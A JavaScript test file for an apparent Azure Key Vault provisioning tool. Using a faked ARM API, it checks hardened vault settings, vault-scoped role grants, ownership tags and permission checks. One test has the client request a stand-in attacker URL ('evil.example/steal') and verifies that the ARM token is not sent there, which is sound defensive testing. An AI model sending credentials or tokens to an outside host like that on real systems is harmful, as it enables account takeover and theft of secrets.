import { ArmClient } from '../providers/azure/arm.js';
import { listSubscriptions, provisionVault, waitUntilAccessible, actionMatches, ROLES, OWNER_TAG } from '../providers/azure/provisioning.js';
import { forbidden } from '../errors.js';

const SUB = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';
const TENANT = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';
const OID = 'cccccccc-cccc-4ccc-8ccc-cccccccccccc';

const json = (status, body, headers = {}) => ({
  status,
  ok: status >= 200 && status < 300,
  headers: { get: (k) => headers[k.toLowerCase()] ?? null },
  text: async () => (body === undefined ? '' : JSON.stringify(body)),
});

/** A scripted fake of the ARM endpoints used during provisioning. */
const OWNER = { actions: ['*'], notActions: [] };
const CONTRIBUTOR = { actions: ['*'], notActions: ['Microsoft.Authorization/*/Write', 'Microsoft.Authorization/*/Delete'] };

function createFakeArm({
  existingVault = null,
  otherUsersVault = null,
  roleAssignments = [],
  roleAssignmentStatus = 201,
  providerRegistered = true,
  permissions = [OWNER],
  rgExists = false,
} = {}) {
  const state = { requests: [], vault: existingVault, registered: providerRegistered, roleAssignments: [...roleAssignments], rgCreated: false, rgExists };
  const fetchImpl = async (url, init) => {
    const u = new URL(url);
    const method = init.method;
    const body = init.body ? JSON.parse(init.body) : undefined;
    state.requests.push({ method, path: u.pathname, query: Object.fromEntries(u.searchParams), body, auth: init.headers.Authorization });
    const p = u.pathname;

    if (p.endsWith('/providers/Microsoft.KeyVault') && method === 'GET') {
      return json(200, { registrationState: state.registered ? 'Registered' : 'Registering' });
    }
    if (p.endsWith('/providers/Microsoft.KeyVault/register')) {
      state.registered = true;
      return json(200, {});
    }
    if (p === `/subscriptions/${SUB}/resources`) {
      const all = [state.vault, otherUsersVault].filter(Boolean).map((v) => ({ id: v.id, type: 'Microsoft.KeyVault/vaults', tags: v.tags }));
      const m = /tagName eq '([^']+)' and tagValue eq '([^']+)'/.exec(u.searchParams.get('$filter') ?? '');
      return json(200, { value: all.filter((r) => !m || r.tags?.[m[1]] === m[2]) });
    }
    if (p === `/subscriptions/${SUB}/providers/Microsoft.Authorization/permissions`) {
      return json(200, { value: permissions });
    }
    if (p === `/subscriptions/${SUB}/resourcegroups/securevault-rg`) {
      if (method === 'GET') return state.rgExists ? json(200, { id: p, tags: { costCenter: '42' } }) : json(404, { error: { code: 'ResourceGroupNotFound' } });
      if (method === 'PUT') {
        state.rgCreated = true;
        state.rgExists = true;
        return json(201, { id: p });
      }
    }
    if (p.endsWith('/checkNameAvailability')) return json(200, { nameAvailable: true });
    if (p.includes('/providers/Microsoft.KeyVault/vaults/') && !p.includes('roleAssignments')) {
      if (method === 'PUT') {
        const name = p.split('/').pop();
        state.vault = {
          id: p,
          name,
          tags: body.tags,
          location: body.location,
          properties: { ...body.properties, vaultUri: `https://${name}.vault.azure.net/`, provisioningState: 'Succeeded' },
        };
        return json(200, state.vault);
      }
      return json(200, state.vault);
    }
    if (p.endsWith('/roleAssignments') && method === 'GET') {
      return json(200, { value: state.roleAssignments });
    }
    if (p.includes('/roleAssignments/') && method === 'PUT') {
      if (roleAssignmentStatus !== 201) return json(roleAssignmentStatus, { error: { code: 'AuthorizationFailed', message: 'no' } });
      state.roleAssignments.push({ properties: body.properties });
      return json(201, {});
    }
    return json(404, { error: { code: 'NotFound', message: p } });
  };
  const arm = new ArmClient({ getToken: async () => ({ token: 'tok' }), fetchImpl, sleep: async () => {} });
  return { arm, state };
}

const principal = { id: OID, type: 'User' };
const ownVault = (props = {}) => ({
  id: `/subscriptions/${SUB}/resourceGroups/my-rg/providers/Microsoft.KeyVault/vaults/securevault-0011223344`,
  name: 'securevault-0011223344',
  location: 'northeurope',
  tags: { 'managed-by': 'securevault', [OWNER_TAG]: OID },
  properties: { vaultUri: 'https://securevault-0011223344.vault.azure.net/', enableRbacAuthorization: true, ...props },
});
const base = { subscriptionId: SUB, tenantId: TENANT, location: 'westeurope', principal, waitForDataPlane: async () => {}, sleep: async () => {} };

describe('Azure provisioning', () => {
  it('creates a hardened vault and grants the user Key Vault Secrets Officer', async () => {
    const { arm, state } = createFakeArm({ providerRegistered: false });
    const steps = [];
    const result = await provisionVault(arm, { ...base, step: (key) => (steps.push(key), { done() {} }) });

    expect(result).toEqual(
      expect.objectContaining({ kind: 'azure-keyvault', subscriptionId: SUB, tenantId: TENANT, resourceGroup: 'securevault-rg', reused: false })
    );
    expect(result.vaultName).toMatch(/^securevault-[0-9a-f]{10}$/);
    expect(result.vaultUri).toBe(`https://${result.vaultName}.vault.azure.net/`);
    expect(state.rgCreated).toBe(true);
    expect(state.registered).toBe(true);

    const props = state.vault.properties;
    expect(props).toEqual(
      expect.objectContaining({
        tenantId: TENANT,
        enableRbacAuthorization: true,
        enableSoftDelete: true,
        enablePurgeProtection: true,
        softDeleteRetentionInDays: 90,
        accessPolicies: [],
      })
    );
    const assignment = state.requests.find((r) => r.method === 'PUT' && r.path.includes('/roleAssignments/'));
    expect(assignment.path.startsWith(state.vault.id)).toBe(true); // scoped to the vault only
    expect(assignment.body.properties.roleDefinitionId.endsWith(ROLES.secretsOfficer)).toBe(true);
    expect(assignment.body.properties.principalId).toBe(OID);
    expect(state.vault.tags).toEqual({ 'managed-by': 'securevault', [OWNER_TAG]: OID });
    expect(steps).toEqual(['provider', 'discover', 'permissions', 'resource-group', 'vault', 'role', 'access']);
  });

  it('reuses YOUR existing vault (second computer) without creating anything', async () => {
    const { arm, state } = createFakeArm({
      existingVault: ownVault(),
      roleAssignments: [{ properties: { roleDefinitionId: `/x/roleDefinitions/${ROLES.secretsOfficer}` } }],
    });
    const result = await provisionVault(arm, base);
    expect(result).toEqual(expect.objectContaining({ reused: true, vaultName: 'securevault-0011223344', resourceGroup: 'my-rg', location: 'northeurope' }));
    expect(state.rgCreated).toBe(false);
    expect(state.requests.some((r) => r.method === 'PUT')).toBe(false);
  });

  it("never joins someone else's SecureVault vault in a shared subscription", async () => {
    const theirs = { ...ownVault(), tags: { 'managed-by': 'securevault', [OWNER_TAG]: 'ffffffff-ffff-4fff-8fff-ffffffffffff' } };
    const { arm, state } = createFakeArm({ otherUsersVault: theirs });
    const result = await provisionVault(arm, base);
    expect(result.reused).toBe(false);
    expect(result.vaultName).not.toBe(theirs.name);
    expect(state.requests.some((r) => r.path.startsWith(theirs.id))).toBe(false);
  });

  it('refuses to reuse a vault that is not set up for RBAC or blocks network access', async () => {
    for (const props of [{ enableRbacAuthorization: false }, { publicNetworkAccess: 'Disabled' }]) {
      const { arm } = createFakeArm({ existingVault: ownVault(props) });
      await expect(provisionVault(arm, base)).rejects.toMatchObject({ code: 'VALIDATION' });
    }
  });

  it('checks permissions BEFORE creating anything (a Contributor cannot grant the role)', async () => {
    const { arm, state } = createFakeArm({ permissions: [CONTRIBUTOR] });
    await expect(provisionVault(arm, base)).rejects.toMatchObject({ code: 'FORBIDDEN', message: expect.stringContaining('Nothing was created') });
    expect(state.requests.filter((r) => r.method === 'PUT')).toEqual([]);
    expect(state.vault).toBeNull();
  });

  it('a Contributor can still reuse their vault when the role is already assigned', async () => {
    const { arm } = createFakeArm({
      permissions: [CONTRIBUTOR],
      existingVault: ownVault(),
      roleAssignments: [{ properties: { roleDefinitionId: `/x/roleDefinitions/${ROLES.secretsOfficer}` } }],
    });
    await expect(provisionVault(arm, base)).resolves.toMatchObject({ reused: true });
  });

  it('uses an existing resource group as-is instead of overwriting its tags', async () => {
    const { arm, state } = createFakeArm({ rgExists: true });
    await provisionVault(arm, base);
    expect(state.requests.some((r) => r.method === 'PUT' && r.path.endsWith('/resourcegroups/securevault-rg'))).toBe(false);
    expect(state.vault).not.toBeNull();
  });

  it('matches Azure RBAC action wildcards', () => {
    expect(actionMatches('*', 'Microsoft.Authorization/roleAssignments/write')).toBe(true);
    expect(actionMatches('Microsoft.Authorization/*/Write', 'Microsoft.Authorization/roleAssignments/write')).toBe(true);
    expect(actionMatches('Microsoft.KeyVault/*', 'Microsoft.Authorization/roleAssignments/write')).toBe(false);
  });

  it('explains a role assignment refused by Azure despite the permission check', async () => {
    const { arm } = createFakeArm({ roleAssignmentStatus: 403 });
    await expect(provisionVault(arm, base)).rejects.toMatchObject({ code: 'FORBIDDEN', message: expect.stringContaining('Role Based Access Control Administrator') });
  });

  it('validates inputs before calling Azure', async () => {
    const { arm, state } = createFakeArm();
    await expect(provisionVault(arm, { ...base, subscriptionId: 'nope' })).rejects.toMatchObject({ code: 'VALIDATION' });
    await expect(provisionVault(arm, { ...base, resourceGroup: 'bad/name' })).rejects.toMatchObject({ code: 'VALIDATION' });
    expect(state.requests).toHaveLength(0);
  });

  it('lists subscriptions across tenants and skips directories that need extra sign-in', async () => {
    const T2 = 'dddddddd-dddd-4ddd-8ddd-dddddddddddd';
    const fetchImpl = async (url, init) => {
      const u = new URL(url);
      if (u.pathname === '/tenants') return json(200, { value: [{ tenantId: TENANT, displayName: 'Home' }, { tenantId: T2, displayName: 'Other' }] });
      if (u.pathname === '/subscriptions') {
        return init.headers.Authorization === `Bearer tok-${TENANT}`
          ? json(200, { value: [{ subscriptionId: SUB, displayName: 'Pay-As-You-Go', tenantId: TENANT, state: 'Enabled' }] })
          : json(401, { error: { code: 'InvalidAuthenticationToken' } });
      }
      return json(404, {});
    };
    const arm = new ArmClient({ getToken: async (_s, o) => ({ token: `tok-${o?.tenantId ?? 'home'}` }), fetchImpl, sleep: async () => {} });
    const result = await listSubscriptions(arm);
    expect(result.subscriptions).toEqual([expect.objectContaining({ subscriptionId: SUB, tenantName: 'Home' })]);
    expect(result.inaccessibleTenants).toEqual([{ tenantId: T2, name: 'Other' }]);
  });

  it('retries throttled ARM requests and follows nextLink', async () => {
    let calls = 0;
    const fetchImpl = async (url) => {
      calls++;
      if (calls === 1) return json(429, {}, { 'retry-after': '1' });
      const u = new URL(url);
      if (!u.searchParams.has('page')) return json(200, { value: [1], nextLink: 'https://management.azure.com/x?page=2' });
      return json(200, { value: [2] });
    };
    const arm = new ArmClient({ getToken: async () => ({ token: 't' }), fetchImpl, sleep: async () => {} });
    expect(await arm.list('/x', { apiVersion: '1' })).toEqual([1, 2]);
    expect(calls).toBe(3);
  });

  it('refuses to send the ARM token to another host', async () => {
    const arm = new ArmClient({ getToken: async () => ({ token: 't' }), fetchImpl: async () => json(200, {}), sleep: async () => {} });
    await expect(arm.request('GET', 'https://evil.example/steal')).rejects.toThrow(/non-ARM/);
  });

  it('waits for RBAC propagation, then gives up with the last error', async () => {
    let n = 0;
    await waitUntilAccessible(
      async () => {
        if (++n < 3) throw forbidden('not yet');
      },
      { sleep: async () => {} }
    );
    expect(n).toBe(3);

    let t = 0;
    await expect(
      waitUntilAccessible(
        async () => {
          throw forbidden('never');
        },
        { sleep: async () => {}, now: () => (t += 60_000), timeoutMs: 120_000 }
      )
    ).rejects.toMatchObject({ code: 'FORBIDDEN' });
  });
});
